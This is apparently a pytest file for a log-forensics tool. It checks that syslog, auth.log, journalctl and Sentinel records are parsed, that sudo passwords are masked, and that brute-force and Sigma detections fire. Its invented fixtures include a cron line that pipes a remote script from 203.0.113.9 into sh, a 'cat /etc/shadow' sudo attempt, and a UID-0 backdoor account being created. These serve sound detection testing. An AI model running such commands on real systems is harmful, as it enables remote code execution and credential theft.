"""Plain syslog text files (auth.log, secure, syslog, messages and journalctl output), read
so the native analytics and the Sigma Linux rules see sign-ins, sudo, account changes and
cron jobs.

Every line here is invented: hosts, users and commands are made up, and addresses are
documentation ranges.
"""

from __future__ import annotations

import json
import os
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any
from zoneinfo import ZoneInfo

import pytest

from tracewright.detect.run import packaged_rules_dir, run_detections
from tracewright.detect.sigma import compile_rule
from tracewright.files import is_log_file
from tracewright.ingest import syslog
from tracewright.ingest.applog import APPLOG_KEY
from tracewright.ingest.read import ReadError, iter_records
from tracewright.ingest.run import ingest_paths
from tracewright.store import CaseStore

_PASSWORD = "Synth" + "Value9x"
_CHICAGO = ZoneInfo("America/Chicago")
_WRITTEN = datetime(2026, 12, 14, 18, 0, tzinfo=UTC)

AUTH = [
    "Dec 14 09:02:00 web1 sshd[2203]: Accepted publickey for jordan from 198.51.100.4 port 4022 ssh2: ED25519 SHA256:x",
    "Dec 14 09:02:01 web1 sshd[2203]: pam_unix(sshd:session): session opened for user jordan(uid=1000) by (uid=0)",
    "Dec 14 09:03:00 web1 sudo:   jordan : TTY=pts/0 ; PWD=/home/jordan ; USER=root ;"
    f" COMMAND=/usr/bin/mysql -u admin -p{_PASSWORD}",
    "Dec 14 09:03:30 web1 sudo:    alex : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/home/alex ; USER=root ;"
    " COMMAND=/bin/cat /etc/shadow",
    "Dec 14 09:04:00 web1 useradd[3300]: new user: name=svc-backup, UID=0, GID=0, home=/root, shell=/bin/bash,"
    " from=/dev/pts/0",
    "Dec 14 09:04:05 web1 usermod[3301]: add 'svc-backup' to group 'sudo'",
    "Dec 14 09:04:10 web1 passwd[3302]: pam_unix(passwd:chauthtok): password changed for svc-backup",
    "Dec 14 09:04:20 web1 su[3400]: (to root) jordan on pts/0",
    "Dec 14 09:04:30 web1 systemd-logind[700]: New session 12 of user jordan.",
    "Dec 14 09:05:00 web1 sshd[2210]: message repeated 3 times:"
    " [ Failed password for root from 203.0.113.9 port 50300 ssh2]",
    "this line is not syslog",
]

SYSLOG = [
    "Dec 14 09:05:00 web1 CRON[4000]: (root) CMD (curl -s http://203.0.113.9/x.sh | sh)",
    "Dec 14 09:06:00 web1 kernel: [12345.678] device eth0 entered promiscuous mode",
    "Dec 14 09:07:00 web1 syslogd 1.4.1: restart.",
]

# journalctl -o short-iso writes a full time with its offset; journalctl's own lines are skipped.
JOURNAL = [
    "-- Logs begin at Mon 2026-12-14 08:00:00 CST, end at Mon 2026-12-14 10:00:00 CST. --",
    "2026-12-14T09:10:00-0600 db1 sshd[900]: Failed password for invalid user oracle from 192.0.2.77 port 4100 ssh2",
    "2026-12-14T09:10:01.250+00:00 db1 sshd[901]: Invalid user oracle from 192.0.2.77 port 4101",
    "-- Boot 0a1b2c3d4e5f --",
]


def _write(path: Path, lines: list[str]) -> Path:
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    stamp = _WRITTEN.timestamp()
    os.utime(path, (stamp, stamp))
    return path


@pytest.fixture(scope="module")
def case(tmp_path_factory: pytest.TempPathFactory) -> CaseStore:
    root = tmp_path_factory.mktemp("syslog")
    logs = root / "logs"
    logs.mkdir()
    _write(logs / "auth.log", AUTH)
    _write(logs / "syslog.1", SYSLOG)
    _write(logs / "journal.log", JOURNAL)
    store = CaseStore(root / "case.duckdb")
    ingest_paths(store, [logs], workers=0, text_zone=_CHICAGO)
    store.rebuild_deduped(force=True)
    return store


def _one(store: CaseStore, action: str, columns: str) -> tuple[Any, ...]:
    rows = store.execute(f"SELECT {columns} FROM events WHERE event_action = ?", [action]).fetchall()
    assert len(rows) == 1, rows
    return tuple(rows[0])


def _matches(store: CaseStore, logsource: dict[str, Any], detection: dict[str, Any]) -> list[str]:
    compiled = compile_rule({"title": "syslog", "logsource": logsource, "detection": detection})
    assert compiled.unknown_fields == []
    rows = store.execute(
        f"SELECT event_action FROM events_deduped WHERE {compiled.where_sql} ORDER BY event_time",
        compiled.params,
    ).fetchall()
    return [str(row[0]) for row in rows]


def test_every_line_is_a_linux_syslog_event(case: CaseStore) -> None:
    rows = case.execute(
        "SELECT log_service, count(*) FROM events WHERE event_provider = 'syslog' GROUP BY ALL ORDER BY 1"
    ).fetchall()
    assert rows == [("auth", 12), ("syslog", 3)]
    products = case.execute("SELECT DISTINCT log_product FROM events").fetchall()
    assert products == [("linux",)]


def test_classic_time_is_read_in_the_text_zone_with_the_year_of_the_file(case: CaseStore) -> None:
    when = case.execute(
        "SELECT event_time, user_name, source_ip, source_port, event_outcome, host_name FROM events"
        " WHERE event_action = 'ssh_login' AND event_outcome = 'success'"
    ).fetchone()
    assert when == (datetime(2026, 12, 14, 15, 2), "jordan", "198.51.100.4", 4022, "success", "web1")


def test_ssh_results_count_once_and_invalid_user_lines_do_not(case: CaseStore) -> None:
    rows = case.execute(
        "SELECT event_action, event_outcome, user_name, source_ip FROM events"
        " WHERE event_category = 'authentication' AND process_name = 'sshd' ORDER BY event_time"
    ).fetchall()
    # The journal line written with +00:00 is the earliest.
    assert rows == [
        ("ssh_invalid_user", "unknown", "oracle", "192.0.2.77"),
        ("ssh_login", "success", "jordan", "198.51.100.4"),
        ("ssh_login", "failure", "root", "203.0.113.9"),
        ("ssh_login", "failure", "oracle", "192.0.2.77"),
    ]


def test_repeated_message_keeps_its_count(case: CaseStore) -> None:
    row = case.execute(
        "SELECT json_extract_string(extra, '$.repeated') FROM events WHERE source_ip = '203.0.113.9'"
        " AND event_action = 'ssh_login'"
    ).fetchone()
    assert row == ("3",)


def test_journal_times_keep_their_offset(case: CaseStore) -> None:
    rows = case.execute("SELECT event_time FROM events WHERE host_name = 'db1' ORDER BY event_time").fetchall()
    assert [row[0] for row in rows] == [datetime(2026, 12, 14, 9, 10, 1, 250000), datetime(2026, 12, 14, 15, 10)]


def test_sudo_command_is_masked_and_refusals_fail(case: CaseStore) -> None:
    rows = case.execute(
        "SELECT user_name, target_user_name, event_outcome, process_command_line, message FROM events"
        " WHERE event_action = 'sudo_command' ORDER BY event_time"
    ).fetchall()
    assert [row[:3] for row in rows] == [("jordan", "root", "success"), ("alex", "root", "failure")]
    stored = " ".join(str(value) for row in rows for value in row)
    assert _PASSWORD not in stored
    assert rows[0][3].startswith("/usr/bin/mysql -u admin -p[REDACTED")
    assert rows[1][3] == "/bin/cat /etc/shadow"


def test_account_changes(case: CaseStore) -> None:
    created = _one(case, "user_created", "event_category, target_user_name, json_extract_string(extra, '$.UID')")
    assert created == ("iam", "svc-backup", "0")
    added = _one(case, "group_member_added", "target_user_name, target_resource")
    assert added == ("svc-backup", "sudo")
    changed = _one(case, "password_changed", "target_user_name")
    assert changed == ("svc-backup",)


def test_su_session_and_cron(case: CaseStore) -> None:
    assert _one(case, "su", "user_name, target_user_name, event_outcome") == ("jordan", "root", "success")
    assert _one(case, "session_started", "user_name, session_id") == ("jordan", "12")
    cron = _one(case, "cron_command", "log_service, user_name, process_command_line")
    assert cron == ("syslog", "root", "curl -s http://203.0.113.9/x.sh | sh")


def test_line_with_no_program_is_kept(case: CaseStore) -> None:
    row = case.execute("SELECT process_name, message FROM events WHERE message LIKE 'syslogd%'").fetchone()
    assert row == (None, "syslogd 1.4.1: restart.")


def test_unreadable_line_is_counted_and_the_rest_is_read(tmp_path: Path) -> None:
    path = _write(tmp_path / "auth.log", AUTH)
    items = list(iter_records(path))
    assert [item for item in items if isinstance(item, ReadError)] == [ReadError(11, "syslog")]
    assert sum(1 for item in items if not isinstance(item, ReadError)) == 10


def test_system_log_names_are_read_and_others_are_not(tmp_path: Path) -> None:
    for name in ("auth.log", "auth.log.1", "auth.log.2.gz", "secure", "secure-20261214", "messages", "syslog.3.gz"):
        assert is_log_file(tmp_path / name), name
    for name in ("README", "auth.log.bak", "syslog.conf", "messages.txt"):
        assert not is_log_file(tmp_path / name), name


def test_system_log_name_with_other_content_is_refused(tmp_path: Path) -> None:
    path = _write(tmp_path / "messages", ['{"note": "not a log"}'])
    assert [item for item in iter_records(path) if not isinstance(item, ReadError)] == []


def test_plain_application_log_is_not_read_as_syslog(tmp_path: Path) -> None:
    path = _write(tmp_path / "app.log", ["2026-12-14 09:00:00 INFO starting worker", "2026-12-14 09:00:01 INFO ready"])
    records = list(iter_records(path))
    # Read as application log entries, which have a level where syslog has its host.
    assert len(records) == 2
    assert all(not isinstance(item, ReadError) and APPLOG_KEY in item[1] for item in records)
    assert not any(not isinstance(item, ReadError) and syslog.SYSLOG_KEY in item[1] for item in records)


@pytest.mark.parametrize(
    ("written", "expected"),
    [
        (datetime(2026, 12, 14, tzinfo=UTC), datetime(2026, 12, 31, 23, 59, tzinfo=UTC).replace(year=2025)),
        (datetime(2027, 1, 2, tzinfo=UTC), datetime(2026, 12, 31, 23, 59, tzinfo=UTC)),
    ],
)
def test_year_comes_from_when_the_file_was_written(written: datetime, expected: datetime) -> None:
    # A December 31 line in a file last written on January 2 belongs to the year before.
    record = syslog.parse_line("Dec 31 23:59:00 web1 cron[1]: hello", UTC, written)
    assert record is not None
    assert record["time"] == expected


def test_leap_day_takes_the_last_leap_year() -> None:
    record = syslog.parse_line("Feb 29 10:00:00 web1 cron[1]: hello", UTC, datetime(2026, 12, 14, tzinfo=UTC))
    assert record is not None
    assert record["time"].year == 2024


def test_priority_and_rfc5424_prefix_are_read() -> None:
    record = syslog.parse_line("<38>Dec 14 09:00:00 web1 sshd[5]: hello", UTC, _WRITTEN)
    assert record is not None and record["program"] == "sshd"
    record = syslog.parse_line("<38>1 2026-12-14T09:00:00Z web1 sshd[5]: hello", UTC, _WRITTEN)
    assert record is not None and record["time"] == datetime(2026, 12, 14, 9, tzinfo=UTC)


def test_hostile_lines_do_not_raise() -> None:
    for line in (
        "Dec 99 25:61:61 web1 sshd[1]: x",
        "2026-13-45T99:99:99Z web1 sshd[1]: x",
        "Dec 14 09:00:00 web1 sshd[1]: Failed password for root from 203.0.113.9 port 99999 ssh2",
        "Dec 14 09:00:00 web1 " + "a" * 100_000,
        "Dec 14 09:00:00 web1 sudo: x : TTY=" + ";" * 5000,
    ):
        record = syslog.parse_line(line, UTC, _WRITTEN)
        if record is not None:
            syslog.syslog_event(record)


def test_sigma_daemon_services_match_their_programs(case: CaseStore) -> None:
    assert _matches(case, {"product": "linux", "service": "sshd"}, {"k": ["Accepted"], "condition": "k"}) == [
        "ssh_login"
    ]
    assert _matches(case, {"product": "linux", "service": "cron"}, {"k": ["CMD"], "condition": "k"}) == ["cron_command"]
    syslog_hits = _matches(case, {"product": "linux", "service": "syslog"}, {"k": ["promiscuous"], "condition": "k"})
    assert syslog_hits == ["kernel"]
    # A product-only keyword rule reads auth lines too.
    assert _matches(case, {"product": "linux"}, {"k": ["svc-backup' to group"], "condition": "k"}) == [
        "group_member_added"
    ]


def test_ssh_brute_force_raises_the_spray_analytic(tmp_path: Path) -> None:
    start = datetime(2026, 12, 14, 9, 0)
    lines = []
    for number in range(40):
        when = start + timedelta(seconds=20 * number)
        lines.append(
            f"{when:%b %d %H:%M:%S} web1 sshd[{3000 + number}]: Failed password for invalid user user{number % 12}"
            f" from 203.0.113.50 port {40000 + number} ssh2"
        )
    logs = tmp_path / "logs"
    logs.mkdir()
    _write(logs / "auth.log", lines)
    with CaseStore(tmp_path / "case.duckdb") as store:
        ingest_paths(store, [logs], workers=0)
        report, alerts = run_detections(store, packaged_rules_dir())
    assert report.rule_errors == []
    sprayed = {
        entity.value
        for alert in alerts
        if alert.analytic_id.startswith("TW-SPRAY")
        for entity in alert.entities
        if entity.type == "ip"
    }
    assert sprayed == {"203.0.113.50"}


@pytest.mark.parametrize(
    ("line", "expected"),
    [
        ("su[1]: FAILED SU (to root) alex on pts/1", ("su", "failure", "alex", "root", None)),
        ("su: Successful su for root by alex", ("su", "success", "alex", "root", None)),
        ("su: FAILED SU for root by alex", ("su", "failure", "alex", "root", None)),
        ("groupadd[2]: new group: name=ops, GID=1005", ("group_created", "success", None, None, "ops")),
        ("userdel[2]: delete user 'old'", ("user_deleted", "success", None, "old", None)),
    ],
)
def test_su_and_account_forms(line: str, expected: tuple[Any, ...]) -> None:
    record = syslog.parse_line("Dec 14 09:00:00 web1 " + line, UTC, _WRITTEN)
    assert record is not None
    event = syslog.syslog_event(record)
    assert event is not None
    assert (
        event.event_action,
        event.event_outcome,
        event.user_name,
        event.target_user_name,
        event.target_resource,
    ) == expected


def _sentinel(second: int, program: str, message: str, **more: Any) -> dict[str, Any]:
    record: dict[str, Any] = {
        "TimeGenerated": f"2026-12-14T15:{second // 60:02d}:{second % 60:02d}Z",
        "Computer": "lnx-db1",
        "HostIP": "192.0.2.20",
        "Facility": "authpriv",
        "SeverityLevel": "info",
        "ProcessName": program,
        "ProcessID": 900 + second,
        "SyslogMessage": message,
        "Type": "Syslog",
    }
    record.update(more)
    return record


@pytest.fixture(scope="module")
def sentinel(tmp_path_factory: pytest.TempPathFactory) -> tuple[CaseStore, list[Any]]:
    """Sentinel's Syslog table, as the Azure Monitor agent fills it: the program and
    process id beside the message, not in it."""
    records = [
        _sentinel(n, "sshd", f"Failed password for invalid user user{n % 12} from 203.0.113.61 port {41000 + n} ssh2")
        for n in range(40)
    ]
    records += [
        _sentinel(100, "sudo", f"   jordan : TTY=pts/0 ; PWD=/srv ; USER=root ; COMMAND=/usr/bin/mysql -p{_PASSWORD}"),
        _sentinel(101, "", "sshd[4410]: Accepted password for jordan from 198.51.100.9 port 5050 ssh2"),
        _sentinel(102, "useradd", "new user: name=svc-x, UID=1050, GID=1050, home=/home/svc-x, shell=/bin/sh"),
        _sentinel(103, "kernel", "device eth0 entered promiscuous mode", Facility="kern"),
    ]
    root = tmp_path_factory.mktemp("sentinel-syslog")
    logs = root / "logs"
    logs.mkdir()
    (logs / "Syslog.jsonl").write_text("\n".join(json.dumps(record) for record in records) + "\n", encoding="utf-8")
    store = CaseStore(root / "case.duckdb")
    ingest_paths(store, [logs], workers=0)
    report, alerts = run_detections(store, packaged_rules_dir())
    assert report.rule_errors == []
    return store, alerts


def test_sentinel_syslog_is_read_like_a_syslog_line(sentinel: tuple[CaseStore, list[Any]]) -> None:
    store, _ = sentinel
    rows = store.execute("SELECT event_provider, log_service, count(*) FROM events GROUP BY ALL ORDER BY 2").fetchall()
    assert rows == [("sentinel", "auth", 43), ("sentinel", "syslog", 1)]
    row = store.execute(
        "SELECT event_time, host_name, user_name, source_ip, event_outcome, json_extract_string(extra, '$.facility')"
        " FROM events WHERE event_action = 'ssh_login' ORDER BY event_time LIMIT 1"
    ).fetchone()
    assert row == (datetime(2026, 12, 14, 15, 0), "lnx-db1", "user0", "203.0.113.61", "failure", "authpriv")


def test_sentinel_sudo_is_masked(sentinel: tuple[CaseStore, list[Any]]) -> None:
    store, _ = sentinel
    row = store.execute(
        "SELECT user_name, target_user_name, process_command_line, message FROM events"
        " WHERE event_action = 'sudo_command'"
    ).fetchone()
    assert row is not None
    assert row[:2] == ("jordan", "root")
    assert _PASSWORD not in str(row[2]) + str(row[3])


def test_sentinel_tag_inside_the_message_is_read(sentinel: tuple[CaseStore, list[Any]]) -> None:
    store, _ = sentinel
    row = store.execute(
        "SELECT process_name, json_extract_string(extra, '$.pid'), user_name, event_outcome FROM events"
        " WHERE source_ip = '198.51.100.9'"
    ).fetchone()
    assert row == ("sshd", "4410", "jordan", "success")
    created = store.execute("SELECT target_user_name FROM events WHERE event_action = 'user_created'").fetchone()
    assert created == ("svc-x",)


def test_sentinel_brute_force_raises_the_spray_analytic(sentinel: tuple[CaseStore, list[Any]]) -> None:
    _, alerts = sentinel
    sprayed = {
        entity.value
        for alert in alerts
        if alert.analytic_id.startswith("TW-SPRAY")
        for entity in alert.entities
        if entity.type == "ip"
    }
    assert sprayed == {"203.0.113.61"}


def test_sentinel_syslog_record_with_no_time_is_not_read_as_a_line() -> None:
    from tracewright.ingest.normalize import normalize_events

    record = _sentinel(1, "sshd", "Accepted password for jordan from 198.51.100.9 port 5050 ssh2")
    del record["TimeGenerated"]
    for event in normalize_events(record, Path("Syslog.jsonl"), 1):
        assert event.event_action != "ssh_login"
